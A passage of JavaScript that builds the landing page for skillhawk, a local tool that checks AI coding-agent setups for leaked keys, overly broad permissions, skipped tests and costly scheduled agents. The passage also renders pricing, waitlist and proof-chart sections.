              <p class="rc-out"><code>Uncommitted agent work: 4 files in 2 worktrees
saved   3 file(s)  ~/dev/shop (main) -&gt; 398af29996</code></p>
              <p class="rc-by">caught by <code>npx skillhawk snapshot</code></p>
            </div>
          </li>
          <li class="rc-line">
            <input type="checkbox" id="i-keys" checked>
            <label for="i-keys"><span class="rc-box"></span><span>Pasting keys into chat</span><span class="rc-amt"><span class="on">1 secret</span><span class="off">none</span></span></label>
            <div class="rc-detail">
              <p class="rc-risk">The key stays in plain text in the session log.</p>
              <p class="rc-out"><code>1 secret in 1 session log(s): 1 anthropic
  anthropic  sk-a…(64 chars)</code></p>
              <p class="rc-by">caught by <code>npx skillhawk logs-secrets</code> (redacts in place)</p>
            </div>
          </li>
          <li class="rc-line">
            <input type="checkbox" id="i-perm">
            <label for="i-perm"><span class="rc-box"></span><span>Auto-approving permissions</span><span class="rc-amt"><span class="on">HIGH</span><span class="off">none</span></span></label>
            <div class="rc-detail">
              <p class="rc-risk">One allow rule can reach your cloud or database accounts.</p>
              <p class="rc-out"><code><span class="hi">HIGH</span> "Bash(aws:*)" reaches cloud or database accounts</code></p>
              <p class="rc-by">caught by <code>npx skillhawk permissions</code></p>
            </div>
          </li>
          <li class="rc-line">
            <input type="checkbox" id="i-done">
            <label for="i-done"><span class="rc-box"></span><span>Letting agents say “done”</span><span class="rc-amt"><span class="on">HIGH</span><span class="off">none</span></span></label>
            <div class="rc-detail">
              <p class="rc-risk">“Done” can mean a test was quietly skipped.</p>
              <p class="rc-out"><code><span class="hi">HIGH</span> test/cart.test.js: 1 test(s) newly skipped</code></p>
              <p class="rc-by">caught by <code>npx skillhawk done --run</code></p>
            </div>
          </li>
        </ul>
        <div class="rc-total">
          <p class="rc-row"><span>Lines on your bill</span><span class="rc-count"></span></p>
          <p class="rc-row big"><span>skillhawk costs</span><span>$0.00</span></p>
        </div>
        <p class="rc-foot">MIT · runs locally · <code>npx skillhawk brief</code></p>
      </div>
      </div>
    </div>
  </div>
</section>`;
function lpNav() {
  return `<header class="lp-nav">
    <a class="lp-word" href="#/">skillhawk</a>
    <nav aria-label="Site"><a href="#/?s=checks">Checks</a><a href="#/?s=proof">Proof</a><a href="#/?s=pricing">Pricing</a><a href="#/browse">Library</a><a href="https://github.com/agentwik-labs/skillhawk">GitHub</a></nav>
    <a class="lp-action" href="https://github.com/agentwik-labs/skillhawk#readme">Install free</a>
  </header>`;
}

function lpFooter() {
  return `<footer class="lp-foot">
    <div class="lp-foot-top">
      <div><h2 class="lp-h">See what your agents left behind.</h2><p class="lp-install"><code>npx skillhawk brief</code> · <a href="https://github.com/agentwik-labs/skillhawk#readme">Install guide on GitHub →</a></p></div>
      <ul class="jf"><li><a href="tools/">All commands</a></li><li><a href="proof/">Proof</a></li><li><a href="#/browse">Library</a></li><li><a href="#/?s=pricing">Pricing</a></li><li><a href="audit/">Team checkup</a></li><li><a href="#/teams">For teams</a></li><li><a href="learn/">Answers</a></li></ul>
      <ul><li><a href="#/browse">Browse all skills</a></li><li><a href="#/examples">Good vs bad</a></li><li><a href="#/create">Create a skill</a></li><li><a href="https://github.com/agentwik-labs/skillhawk">GitHub</a></li><li><a href="${esc(CFG.contact.url)}">${esc(CFG.contact.label)}</a></li></ul>
    </div>
    ${LEGAL_LIVE ? `<nav class="lp-legal-links" aria-label="Legal"><a href="legal/privacy.html">Privacy</a><span aria-hidden="true">·</span><a href="legal/terms.html">Terms</a><span aria-hidden="true">·</span><a href="legal/security.html">Security</a><span aria-hidden="true">·</span><a href="legal/contact.html">Contact</a></nav>` : ''}
    <div class="lp-legal"><span>MIT licensed. Imported skills keep their own licences.</span><span>${location.hostname === 'skillhawk.ai' ? 'No cookies. Anonymous visit counts (Cloudflare Web Analytics).' : 'No cookies, no analytics.'}</span></div>
  </footer>`;
}

function toolRow(t) {
  return `<li><div class="jr-a"><b>${esc(t.name)}</b><span>${esc(t.what)}</span>${t.note ? `<em class="jr-note">${esc(t.note)}</em>` : ''}</div>
    <code class="jr-cmd">${esc(t.cmd)}</code>
    ${t.live ? `<pre class="jr-out" aria-label="Summary of one developer's measured week" data-live="${t.live}">Loading the measured week…</pre>` : t.out ? `<pre class="jr-out" aria-label="Example output">${esc(t.out)}</pre>` : `<span class="jr-out none">${esc(t.noOut || '')}</span>`}</li>`;
}

function stepHead(s, extra = '') {
  return `<div class="x-head"><h2 id="${s.id}-h" class="lp-h"><span class="jn">${s.step}.</span> ${esc(s.h)}</h2>
    <div class="j-side"><p class="v-lede">${esc(s.promise)}</p><p class="tier${s.tier === PILOT ? ' pilot' : ''}">${s.tier}</p>${extra}</div></div>`;
}

function stepSection(s, after = '') {
  return `<section class="v-sec j-step" id="${s.id}" aria-labelledby="${s.id}-h">
      ${stepHead(s)}
      <ul class="jr">${s.tools.map(toolRow).join('')}</ul>
      ${after}
    </section>`;
}

function protectSection(id = 'protect') {
  const s = PROTECT;
  return `<section class="v-sec j-step j-dark" id="${id}" aria-labelledby="${s.id}-h">
      ${stepHead(s)}
      <div class="jgs">${s.groups.map((g) => `<div class="jg"><h3 class="jg-h">${esc(g.name)}</h3><ul class="jr">${g.tools.map(toolRow).join('')}</ul></div>`).join('')}</div>
    </section>`;
}

function roadmapStrip() {
  return `<section class="v-sec rm" aria-labelledby="rm-h">
      <h2 id="rm-h" class="rm-h">Planned, not built</h2>
      <ul class="rm-list">${ROADMAP.map((r) => `<li>${esc(r)}</li>`).join('')}</ul>
    </section>`;
}

// A pre-order button goes to its Stripe Payment Link once web/config.js has one; until then, to the reserve form.
const preorderHref = (id) => CFG.preorder?.[id] || `#/?s=reserve-${id}`;

function pricingSection(id = 'pricing') {
  const P = PRICING;
  return `<section class="v-sec pr" id="${id}" aria-labelledby="${id}-h">
      <h2 class="lp-h" id="${id}-h">${esc(P.heading)}</h2>
      <ul class="pr-grid">${P.plans.map((p) => `<li class="pr-card${p.featured ? ' pr-featured' : ''}">
        <h3>${esc(p.name)}</h3>
        <p class="pr-price"><b>${esc(p.price)}</b>${p.per ? `<span>${esc(p.per)}</span>` : ''}</p>
        <p class="pr-blurb">${esc(p.blurb)}</p>
        <ul class="pr-items">${p.items.map((x) => `<li>${esc(x)}</li>`).join('')}</ul>
        <a class="${p.cta.code ? 'pr-code' : 'lp-action'}" href="${esc(p.cta.preorder ? preorderHref(p.cta.preorder) : p.cta.href)}">${p.cta.code ? `<code>${esc(p.cta.label)}</code>` : esc(p.cta.label)}</a>
      </li>`).join('')}</ul>
      <p class="pr-note">${esc(P.note)}</p>
    </section>`;
}

function teamsCta(id) {
  return `<section class="lp-cta" aria-labelledby="${id}-h" id="ask">
      <h2 class="lp-h" id="${id}-h">Join the Teams waitlist.</h2>
      <p class="v-lede">Tell us your team size, which agents you use and what you would want first. The first teams on the list shape what ships first.</p>
      <p><a class="lp-action" href="mailto:hello@skillhawk.ai?subject=Skillhawk%20Teams%20waitlist&body=Team%20size%3A%20%0AAgents%20we%20use%20(Claude%20Code%2C%20Codex%2C%20Cursor%2C%20other)%3A%20%0AWhat%20we%20would%20want%20first%3A%20">Email us to join</a></p>
      <p class="cta-note">Opens an email to hello@skillhawk.ai. No payment is collected.</p>
    </section>`;
}

// ---- the library: Skillhawk's own grades for every public skill (web/media/library.json, built by tools/build-library.mjs)
let libraryP;
function loadLibrary() {
  libraryP ||= fetch('media/library.json').then((r) => (r.ok ? r.json() : null)).then((l) => {
    if (!l || !Array.isArray(l.skills)) return null;
    l.byId = new Map(l.skills.map((s) => [s.id, s]));
    return l;
  }).catch(() => null);
  return libraryP;
}
const SECURE_LABEL = { clean: 'No security findings', low: 'Low-risk security notes', medium: 'Medium security findings', high: 'High security findings' };
function judgeChips(j) {
  if (!j) return '';
  return `<span class="gchip" title="Graded ${esc(j.grade)} (${j.score}/100) by skillhawk review">${esc(j.grade)}</span><span class="schip ${j.secure}" title="skillhawk secure">${esc(j.secure === 'clean' ? 'secure' : `${j.secure} risk`)}</span>`;
}

const RULE_WORDS = { bloat: 'length paid on every load', 'description-no-when': 'a description that never says when to use it', 'broken-link': 'broken links', contradiction: 'contradictions', 'thin-body': 'almost no instructions', frontmatter: 'broken frontmatter', 'trigger-hijack': 'triggers that steal other skills\' work' };
// The most common non-heuristic findings among D and F skills, counted from the library itself.
function why(l) {
  const c = {};
  for (const s of l.skills) if ('DF'.includes(s.grade)) for (const r of new Set(s.top.map((f) => f.rule))) if (RULE_WORDS[r]) c[r] = (c[r] || 0) + 1;
  const top = Object.entries(c).sort((a, b) => b[1] - a[1]).slice(0, 3).map(([r]) => RULE_WORDS[r]);
  return top.length ? `, most often for ${top.slice(0, -1).join(', ')}${top.length > 1 ? ' or ' : ''}${top[top.length - 1]}` : '';
}
function chartGrades(l) {
  const order = ['A', 'B', 'C', 'D', 'F'];
  const max = Math.max(...order.map((g) => l.grades[g] || 0));
  const df = (l.grades.D || 0) + (l.grades.F || 0);
  const body = `<ul class="gd">${order.map((g) => `<li><span class="gchip">${g}</span>${hbar(pc(l.grades[g] || 0, max), 'var(--ink)', 18, `Grade ${g}: ${l.grades[g] || 0} skills`)}<b>${l.grades[g] || 0}</b></li>`).join('')}</ul>
    <p class="gd-sec">Security: <b>${l.secure.clean}</b> clean, <b>${l.secure.low}</b> low, <b>${l.secure.medium}</b> medium, <b>${l.secure.high}</b> high.</p>`;
  return proofFigure({ id: 'pf-lib', cls: 'lib-fig', title: `Grades across ${l.total} public skills`,
    takeaway: `${l.grades.A} get an A. ${df} get a D or F${why(l)}.`,
    body, table: numTable(['Grade', 'Skills'], order.map((g) => [g, l.grades[g] || 0])), source: `skillhawk review and skillhawk secure, run over the library on ${fmtDate(l.generatedAt)}` });
}

function libCard(j) {
  const ref = j.scope === 'public' ? j.name : j.id;
  return `<li class="lc"><a class="lc-a" href="#/skill/${esc(j.id)}"><span class="lc-t">${esc(j.title)}</span><span class="lc-d">${esc(j.description)}</span></a>
    <div class="lc-m">${judgeChips(j)}<span class="lc-src">${esc(j.scope === 'public' ? 'Skillhawk' : j.source.repo || 'community')}${j.source.licence ? ` · ${esc(j.source.licence)}` : ''}</span></div>
    ${cmd(`npx skillhawk install ${ref}`)}</li>`;
}

async function librarySection(el) {
  const l = await loadLibrary();
  if (!l) { el.remove(); return; }
  const picks = l.featured.map((id) => l.byId.get(id)).filter(Boolean);
  el.innerHTML = `<div class="x-head"><h2 id="library-h" class="lp-h">${l.total} public skills, graded by our own reviewer.</h2>
      <div class="j-side"><p class="v-lede">${l.scopes.public} written by us, ${l.scopes.community} imported from open-source repositories with their licences kept. Every grade comes from the same review and security code you run locally; none is set by hand.</p></div></div>
    <div class="lib">${chartGrades(l)}
      <p class="lib-note">Installing needs a registry: <code>npx skillhawk seed --community &amp;&amp; npx skillhawk serve</code>, then the command on each card.</p>
      <div class="lib-picks"><h3 class="lib-h">Top-graded in each category</h3><ul class="lcs">${picks.map(libCard).join('')}</ul>
      <a class="lp-link" href="#/browse">Browse all ${l.total} with grade and security filters →</a></div></div>`;
  copyButtons(el);
}

// ---- proof charts: inline SVG drawn from web/media/proof.json (real runs; each block names its source) ----------
const GRAY = '#8a8a8a';
const pc = (v, max) => +(v / max * 100).toFixed(2);
function numTable(head, rows) {
  return `<div class="pf-tw"><table><thead><tr>${head.map((x) => `<th scope="col">${esc(x)}</th>`).join('')}</tr></thead><tbody>${rows.map((r) => `<tr>${r.map((c, i) => (i ? `<td>${esc(String(c))}</td>` : `<th scope="row">${esc(String(c))}</th>`)).join('')}</tr>`).join('')}</tbody></table></div>`;
}
function proofFigure({ id, cls = '', title, takeaway, body, table, source }) {
  return `<figure class="pf ${cls}" aria-labelledby="${id}-t" aria-describedby="${id}-k">
    <h3 id="${id}-t" class="pf-t">${title}</h3>
    <p id="${id}-k" class="pf-k">${takeaway}</p>
    ${body}
    <details class="pf-d"><summary>Show the numbers</summary>${table}</details>
    <figcaption class="pf-s">Source: ${esc(source)}</figcaption>
  </figure>`;
}
// A horizontal bar whose left end sits square on the baseline and whose data end is rounded (percent units, so it
// stays crisp at any width).
function hbar(w, fill, h = 14, tip = '') {
  return `<svg class="pf-bar" width="100%" height="${h}" aria-hidden="true" focusable="false"><rect x="0" y="0" width="100%" height="${h}" rx="4" fill="var(--track)"/>${w > 0 ? `<rect x="0" y="0" width="${w}%" height="${h}" rx="4" fill="${fill}"><title>${esc(tip)}</title></rect><rect x="0" y="0" width="${Math.min(w, 1.5)}%" height="${h}" fill="${fill}"/>` : ''}</svg>`;
}

function chartLift(d) {
  const rows = [...d.rows].sort((a, b) => (b.with - b.without) - (a.with - a.without));
  const body = `<div class="pf-legend" aria-hidden="true"><span><i class="dot" style="background:${GRAY}"></i>Without the skill</span><span><i class="dot" style="background:var(--accent)"></i>With the skill</span></div>
    <ol class="db">${rows.map((r) => {
      const up = r.with - r.without;
      return `<li><span class="db-n">${esc(r.skill)}</span><span class="db-v"><span class="a">${r.without}%</span> to <b>${r.with}%</b> <em>${up ? `+${up} pts` : 'no change'}</em></span>
      <svg class="db-svg" width="100%" height="20" aria-hidden="true" focusable="false"><rect x="0" y="9" width="100%" height="2" fill="var(--track)"/>${up ? `<rect x="${r.without}%" y="8" width="${up}%" height="4" fill="var(--accent)" opacity=".3"/>` : ''}<circle cx="${r.without}%" cy="10" r="7" fill="${GRAY}" stroke="var(--panel)" stroke-width="2"><title>${esc(r.skill)} without the skill: ${r.without}%</title></circle><circle cx="${r.with}%" cy="10" r="7" fill="var(--accent)" stroke="var(--panel)" stroke-width="2"><title>${esc(r.skill)} with the skill: ${r.with}%</title></circle></svg></li>`;
    }).join('')}</ol>
    <div class="pf-axis" aria-hidden="true"><span>0%</span><span>50%</span><span>100%</span></div>`;
  return proofFigure({ id: 'pf-lift', cls: 'w7', title: 'Same task, same model, with and without the skill',
    takeaway: 'In 2 runs per task, the skill raised the score on three of four tasks. On the fourth the model already scored 100% on its own. A small sample.',
    body, table: numTable(['Skill', 'Without', 'With', 'Lift'], rows.map((r) => [r.skill, `${r.without}%`, `${r.with}%`, `+${r.with - r.without} pts`])), source: `${d.source}. Graded by fixed checks, no AI judge.` });
}

function chartPrecision(d) {
  const body = `<ol class="gr">${d.skills.map((s, i) => `<li><span class="gr-n">${esc(s)}</span><span class="chip before" aria-label="before: ${d.before[i]}">${d.before[i]}</span><span class="gr-ar" aria-hidden="true">→</span><span class="chip after${d.after[i] === 'A' ? ' a' : ''}" aria-label="after: ${d.after[i]}">${d.after[i]}</span></li>`).join('')}</ol>
    <div class="pf-legend" aria-hidden="true"><span><i class="sq before"></i>Grade before tuning</span><span><i class="sq after"></i>Grade after</span></div>`;
  const as = d.after.filter((g) => g === 'A').length;
  return proofFigure({ id: 'pf-prec', cls: 'w5', title: 'Fewer false alarms from the reviewer',
    takeaway: `Six carefully written skills from another team. The first reviewer graded two of them D and one F. After tuning, ${as} of 6 get an A and none falls below B.`,
    body, table: numTable(['Skill', 'Before', 'After'], d.skills.map((s, i) => [s, d.before[i], d.after[i]])), source: d.source });
}

function chartTokens(d) {
  const segs = [['Cache reads', d.split_m.cache_read, 'var(--accent)'], ['Cache writes', d.split_m.cache_write, 'var(--ink)'], ['Output', d.split_m.output, GRAY], ['Input', d.split_m.input, '#c4c4c4']];
  const share = (v) => (v / d.total_m * 100);
  let x = 0;
  const stack = `<svg class="pf-stack" width="100%" height="44" aria-hidden="true" focusable="false">${segs.map(([n, v, c]) => { const w = share(v); const r = `<rect x="${x.toFixed(2)}%" y="0" width="${w.toFixed(2)}%" height="44" fill="${c}" stroke="var(--panel)" stroke-width="2"><title>${n}: ${v}M tokens (${w.toFixed(1)}%)</title></rect>`; x += w; return r; }).join('')}</svg>`;
  const legend = `<ul class="pf-keys">${segs.map(([n, v, c]) => `<li><i class="sq" style="background:${c}"></i><b>${n}</b><span>${v < 1 ? v.toFixed(2) : v.toFixed(1)}M · ${share(v) < 0.1 ? '<0.1' : share(v) < 1 ? share(v).toFixed(1) : Math.round(share(v))}%</span></li>`).join('')}</ul>`;
  const max = Math.max(...d.daily_m.map((r) => r[1]));
  const min = Math.min(...d.daily_m.map((r) => r[1]));
  const H = 150, base = 126, top = 22, n = d.daily_m.length, slot = 100 / n, bw = slot * 0.62;
  const cols = d.daily_m.map(([day, v], i) => {
    const h = Math.max(2, (v / max) * (base - top)); const y = base - h; const cx = i * slot + slot / 2; const bx = cx - bw / 2;
    const fill = v === max ? 'var(--accent)' : GRAY;
    const lbl = v === max || v === min ? `<text x="${cx.toFixed(2)}%" y="${y - 7}" text-anchor="middle" class="pf-vl">${v}M</text>` : '';
    return `<rect x="${bx.toFixed(2)}%" y="${y}" width="${bw.toFixed(2)}%" height="${h}" rx="4" fill="${fill}"><title>Nov ${day.slice(3)}: ${v}M tokens</title></rect><rect x="${bx.toFixed(2)}%" y="${base - Math.min(4, h)}" width="${bw.toFixed(2)}%" height="${Math.min(4, h)}" fill="${fill}"/>${lbl}<text x="${cx.toFixed(2)}%" y="${H - 6}" text-anchor="middle" class="pf-dl">${Number(day.slice(3))}</text>`;
  }).join('');
  const daily = `<svg class="pf-cols" width="100%" height="${H}" aria-hidden="true" focusable="false"><rect x="0" y="${base}" width="100%" height="2" fill="var(--track)"/>${cols}</svg>`;
  const body = `<div class="tk">
      <div class="tk-main"><p class="tk-big"><b>${Math.round(share(d.split_m.cache_read))}%</b> of ${d.total_m}M tokens were cache reads</p>${stack}${legend}</div>
      <div class="tk-side"><p class="tk-h">Tokens per day, November ${Number(d.daily_m[0][0].slice(3))} to ${Number(d.daily_m[n - 1][0].slice(3))}</p>${daily}</div>
    </div>`;
  return proofFigure({ id: 'pf-tok', cls: 'w12', title: 'Where one developer\'s tokens went in a week',
    takeaway: `Almost everything was the agent re-reading context it had already seen. New input was ${d.split_m.input}M tokens. We have not yet measured whether skillhawk map reduces that.`,
    body, table: numTable(['Kind or day', 'Tokens (millions)'], [...segs.map(([n, v]) => [n, v]), ...d.daily_m.map(([day, v]) => [`Nov ${Number(day.slice(3))}`, v])]), source: `${d.source}. Measured with skillhawk tokens.` });
}

function chartTrace(d) {
  const max = Math.max(...d.bits.map((b) => b[1]));
  const body = `<ul class="tr">${d.bits.map(([name, bits]) => {
    const ai = /AI rewrite/.test(name);
    return `<li class="${ai ? 'ai' : ''}"><span class="tr-n">${esc(name)}</span><span class="tr-v">${bits} bits · ${ai ? 'traced correctly, 1 of 1 rewritten copy' : 'traced correctly 10/10'}</span>${hbar(pc(bits, max), ai ? 'var(--accent)' : GRAY, 14, `${name}: ${bits} bits of evidence`)}</li>`;
  }).join('')}</ul>`;
  return proofFigure({ id: 'pf-trace', cls: 'w7', title: 'Evidence left in a leaked copy, by what was done to it',
    takeaway: 'Each change wipes out some of the marks. In each tested case, including one copy a real AI model reworded, the copy still traced to the right person. Small samples, mostly simulated.',
    body, table: numTable(['What was done to the copy', 'Evidence (bits)', 'Result'], d.bits.map(([n, b]) => [n, b, /AI rewrite/.test(n) ? 'traced correctly (1 of 1)' : 'traced correctly (10/10)'])), source: `${d.source.split(';')[0]}. The paraphrase row is simulated; the AI rewrite row is one real Claude Haiku rewrite of one copy.` });
}

function chartScan(d) {
  const facts = [[d.ship_scripts, 'ship scripts that can run on your machine'], [d.network_calls, 'make network calls'], [d.fail_format, 'fail the skill format'], [d.confirmed_malicious, 'confirmed malicious']];
  const body = `<p class="sc-big"><b>${d.skills}</b> public skills scanned</p>
    <ul class="sc">${facts.map(([v, t]) => `<li><b>${v}</b><span>${esc(t)}</span><span class="sc-p">${Math.round(v / d.skills * 100)}% of ${d.skills}</span>${hbar(pc(v, d.skills), v ? 'var(--ink)' : GRAY, 8, `${v} of ${d.skills}`)}</li>`).join('')}</ul>`;
  return proofFigure({ id: 'pf-scan', cls: 'w5', title: 'What 511 public skills from 34 leaderboard repos contain',
    takeaway: `We found nothing malicious. But about one in five ships a script, and one in six calls the network, so a skill is code worth checking before it runs.`,
    body, table: numTable(['Finding', 'Skills', `Share of ${d.skills}`], facts.map(([v, t]) => [t, v, `${Math.round(v / d.skills * 100)}%`])), source: d.source });
}

// A summary of the measured week, built only from the numbers in proof.json. It is not `skillhawk tokens` output.
function tokensExcerpt(d) {
  const f = (m) => (m >= 1 ? `${m.toFixed(1)}M` : `${(m * 1000).toFixed(1)}k`);
  const peak = d.daily_m.reduce((a, b) => (b[1] > a[1] ? b : a));
  const sessions = (d.source.match(/(\d+) sessions/) || [])[1];
  const s = d.split_m;
  const txt = `Summary of one developer's measured week: ${f(d.total_m)} tokens
${sessions ? `${sessions} sessions · ` : ''}cache reads ${Math.round(s.cache_read / d.total_m * 100)}% of all tokens
input ${f(s.input)} · output ${f(s.output)}
cache wr ${f(s.cache_write)} · cache rd ${f(s.cache_read)}
busiest day ${peak[0]}: ${f(peak[1])}`;
  document.querySelectorAll('[data-live="tokens"]').forEach((x) => { x.textContent = txt; });
}

async function proofCharts(el) {
  try {
    const r = await fetch('media/proof.json');
    if (!r.ok) throw new Error(String(r.status));
    const d = await r.json();
    tokensExcerpt(d.tokens);
    el.innerHTML = chartLift(d.lift) + chartPrecision(d.reviewer_precision) + chartTokens(d.tokens) + chartTrace(d.trace) + chartScan(d.scan);
  } catch {
    document.querySelectorAll('[data-live="tokens"]').forEach((x) => { x.textContent = 'The measured week could not be loaded; see web/media/proof.json.'; });
    el.innerHTML = '<p class="pf-k">The measurements could not be loaded. They are in <a href="https://github.com/agentwik-labs/skillhawk/tree/main/reports">the reports folder on GitHub</a>.</p>';
  }
}

// Home: the solo launch film on an ink band, copy left, film right (stacks on phones).
function launchVideo() {
  return `<section class="sec wrap hm-see" id="see-it" aria-labelledby="see-h">
  <div class="hm-grid">
    <div class="see-copy" data-reveal style="--i:0">
      <h2 id="see-h">Watch it catch the bill.</h2>
      <p>49 seconds, no sound. The free checks on one machine: a scheduled agent billing your API key, keys sitting in your session logs, a grade for the codebase. Then what Autopilot adds for $9 a month.</p>
      <p class="see-note">Real skillhawk output, recorded on a sandboxed machine with made-up data.</p>
    </div>
    <figure class="see-vid">
      <video id="launch-video" controls muted playsinline preload="metadata" poster="media/launch-solo-poster.jpg" aria-label="49-second skillhawk launch film, no sound">
        <source src="media/launch-solo.mp4" type="video/mp4">
        <a href="media/launch-solo.mp4">Download the launch film (MP4)</a>
      </video>
    </figure>
  </div>
</section>`;
}

function launchVideoTeams() {
  return `<figure class="vid">
      <video id="teams-video" controls muted playsinline preload="metadata" poster="media/launch-teams-poster.jpg" aria-describedby="tvid-cap">
        <source src="media/launch-teams.mp4" type="video/mp4">
        <a href="media/launch-teams.mp4">Download the Teams video (MP4)</a>
      </video>
      <figcaption id="tvid-cap">54 seconds, no sound: one policy compiled to four coding agents, drift caught on a laptop, knowledge risk from git history, and an offboarding report that keeps the leaver's context. Real output, on a made-up company.</figcaption>
    </figure>`;
}

// Home: one story for conversion. Hook = the free check (works today); conversion = a Watch reservation (email).
// Everything else lives on its own page: /tools/ (every command), /teams (vault), /#/browse (library).
const HERO_OUT = `$ npx skillhawk review .claude/skills

F  engineering-handbook   6 findings
   high  SKILL.md:13  contradicts line 12:
         "indent with tabs" vs "2-space indentation"
C  notes-v2               1 finding
   high  SKILL.md:3   description never says
                      when to use the skill
A  lint-everything        no findings`;
const AGENTS_OUT = `$ npx skillhawk agents
skillhawk agents: 3 need a look

Scheduled agents
 !  cron     claude  */30 * * * *
      bills: API key, pay per token
             (ANTHROPIC_API_KEY)
    launchd  claude  nightly.plist
      bills: subscription token

API keys your shell exports
 !  ~/.zshrc: ANTHROPIC_API_KEY

Agent processes
 !  100  claude  up 3d 4h  no terminal

Nothing was stopped.`;
function heroReserve(id) {
  const paid = CFG.preorder?.watch;
  if (paid) return `<p class="hr-alt"><a class="lp-action" href="${esc(paid)}">Get Autopilot, $9 a month (first 100)</a></p><p class="hr-note">Autopilot runs the free checks for you in the background: it warns when a scheduled agent starts billing an API key, tracks the cost of each headless job and can stop a runaway one. Founding price kept while you stay subscribed; then $19 a month. Cancel any time.</p>`;
  const note = 'Free to join; no payment is collected. Autopilot is built and not on sale yet; we email you when it is.';
  if (!signupOn()) return `<p class="hr-alt"><a class="lp-action" href="${esc(CFG.contact.url)}">${esc(CFG.contact.label)}</a></p><p class="hr-note">${note}</p>`;
  return `<form class="hero-form signup" data-tag="preorder-watch" id="${id}">
      <label for="${id}-email">Autopilot: the free checks, run for you in the background. It warns when a scheduled agent starts billing an API key, tracks the cost of each headless job, can stop a runaway one, and tracks your codebase health and which lessons stick. $9 a month for the first 100 when it goes on sale. Join the waitlist:</label>
      <div class="hf-row"><input id="${id}-email" name="email" type="email" required placeholder="you@company.com" autocomplete="email"><button type="submit">Join the waitlist</button></div>
      <p class="hf-bonus"><b>First 10 on the list:</b> a free written review of your agent setup and skills, by email.</p>
    </form>
    <p class="hr-note" data-note>${note}</p>`;
}

// Home: the receipt. Hook = the free command (works today); conversion = Autopilot. While web/config.js has a
// Stripe link (CFG.preorder.watch) Autopilot is on sale and the buttons buy it; without one, the band is the
// waitlist form. Every number on this page is in BRIEF facts: real sample output, the founder's own counts, #37686.
const STUB = (c, out) => `<div class="stub" data-ui data-stub><code class="p">$ ${c}</code><pre>${out}</pre><span class="n">example machine · dana-mbp</span></div>`;
const HOME_CHECKS = [
  ['Will your plan last the week?', 'Usage pace against your typical week. An estimate in API list prices, not a bill.', 'npx skillhawk usage', 'last 5 hours: $9.65 of about $21.44 (45%)\nthis week is <span class="hi">212%</span> of your typical week'],
  ['Sessions waiting on you', 'Agents stopped on a question while you were in another window.', 'npx skillhawk stuck', 'shop (7f3a9c21): waiting on Bash: npm run migrate · <span class="hi">24 min</span>'],
  ['Save unsaved agent work', 'Saves it to hidden git refs. Your files and branches are untouched, and nothing is pushed.', 'npx skillhawk snapshot', '<span class="ok">saved</span>   3 file(s)  ~/dev/shop (main) -&gt; 398af29996'],
  ['Keys pasted into chats', 'Finds secrets in your session logs and redacts them in place.', 'npx skillhawk logs-secrets', '<span class="hi">1 secret</span> in 1 session log(s): 1 anthropic'],
  ['Agents billing an API key', 'Scheduled agents that pay per token instead of using your subscription.', 'npx skillhawk agents', '<span class="hi">!</span> cron claude */30 * * * *  bills: API key, pay per token'],
  ['Is “done” really done?', 'Runs the tests and flags what changed since the agent started.', 'npx skillhawk done --run', '<span class="hi">HIGH</span> test/cart.test.js: 1 test(s) newly skipped'],
  ['Permission rules', 'Allow rules that reach further than you meant them to.', 'npx skillhawk permissions', '<span class="hi">HIGH</span> "Bash(aws:*)" reaches cloud or database accounts'],
  ['Codebase health', 'A grade for the repo, with findings counted by severity.', 'npx skillhawk health .', 'skillhawk health: B (89/100) · 0 high, 3 medium, 2 low'],
];
const ARROW = '<svg class="arrow" viewBox="0 0 48 48" aria-hidden="true"><path d="M12 36L36 12M16 12h20v20" fill="none" stroke="currentColor" stroke-width="5" stroke-linecap="square"/></svg>';
const BLOCKS = [['s', 84], ['k', 36], ['i', 108], ['l', 12], ['l', 60], ['h', 0], ['a', 96], ['w', 48], ['k', 24]]
  .map(([ch, y], i) => `<g style="--i:${i}"><rect x="${i * 100}" y="${y}" width="96" height="${300 - y}" fill="${ch === 'h' ? '#c41f17' : '#ffffff'}"/><text x="${i * 100 + 8}" y="280" fill="${ch === 'h' ? '#ffffff' : '#111111'}">${ch}</text></g>`).join('');

function homePricing(paid) {
  const buy = paid ? `<a class="hm-btn" href="${esc(paid)}">Get Autopilot, $9 a month (first 100)</a>` : '<a class="hm-btn" href="#/?s=pilot">Join the waitlist</a>';
  return `<section class="sec wrap" id="pricing" aria-labelledby="price-h">
  <div class="price">
    <div class="price-text" data-reveal>
      <h2 id="price-h" class="h-sub">Autopilot runs them for you</h2>
      <p>The checks are free to run yourself (MIT). Autopilot runs them in the background, so the bill gets read even on the days you forget. ${paid
        ? 'The first 100 buyers get the founding price. Your license key appears as soon as you pay; cancel any time.'
        : 'It is built and not on sale yet. Join the waitlist to hear when it opens; the first 100 buyers get the founding price.'}</p>
      <p><a class="link" href="proof/">See the proof page: 511 public skills scanned</a></p>
    </div>
    <div class="price-fig">
      <p class="was" data-reveal>Regular price <s>$19</s> a month</p>
      <div class="fig-row">
        <p class="figure hm-rise" aria-label="Founding price: 9 dollars a month"><span class="cur">$</span>9<span class="per">a month,<br>founding price</span></p>
        <div class="ticket" data-ui aria-hidden="true"><b>Founding price</b>For the first 100 buyers. Kept while you stay subscribed.</div>
      </div>
      <ul class="incl">
        <li data-reveal style="--i:0"><span><strong>$9 a month</strong> for the first 100 buyers, kept for as long as you stay subscribed.</span></li>
        <li data-reveal style="--i:1"><span>After that, $19 a month or $190 a year.</span></li>
        ${paid ? '' : `<li data-reveal style="--i:2"><span><strong>Bonus:</strong> the first 10 people on the waitlist get a free written review of their agent setup and skills, by email.</span></li>
        <li data-reveal style="--i:3"><span><strong>Free to join.</strong> No payment is collected on the waitlist.</span></li>`}
      </ul>
      ${buy}
    </div>
  </div>
</section>`;
}

function homeBand(paid) {
  if (paid) {
    return `<section class="band" id="pilot" aria-labelledby="wl-h">
  <div class="wrap">
    <div class="band-top"><div class="say">
      <h2 id="wl-h" class="h-sub">Get Autopilot, $9 a month (first 100)</h2>
      <p>$9 a month for the first 100, kept while you stay subscribed. Your license key appears as soon as you pay; cancel any time.</p>
    </div></div>
    <a class="join" href="${esc(paid)}" aria-label="Get Autopilot, $9 a month (first 100)"><span data-word>Get${ARROW}</span></a>
  </div>
</section>`;
  }
  const say = `<div class="say">
        <h2 id="wl-h" class="h-sub">Join the Autopilot waitlist</h2>
        <p>Free to join, no payment collected. Confirm by email and you are on the list. The first 10 get the written setup review.</p>
      </div>`;
  if (!signupOn()) {
    return `<section class="band" id="pilot" aria-labelledby="wl-h"><div class="wrap"><div class="band-top">${say}</div>
